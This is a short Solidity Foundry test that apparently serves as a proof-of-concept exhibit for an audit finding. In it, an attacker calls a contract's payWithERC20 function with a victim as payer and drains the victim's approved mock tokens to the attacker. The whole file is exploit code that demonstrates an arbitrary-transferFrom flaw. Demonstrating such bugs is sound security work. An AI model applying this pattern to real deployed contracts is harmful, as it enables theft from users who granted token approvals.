// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L11_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xA77A);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupApproval();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), 100e18, VICTIM, ATTACKER);

        assertEq(mockToken.balanceOf(ATTACKER), 100e18, "attacker did not receive victim funds");
        assertLt(mockToken.balanceOf(VICTIM), victimBefore, "victim balance did not decrease");
    }

    function _setupApproval() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
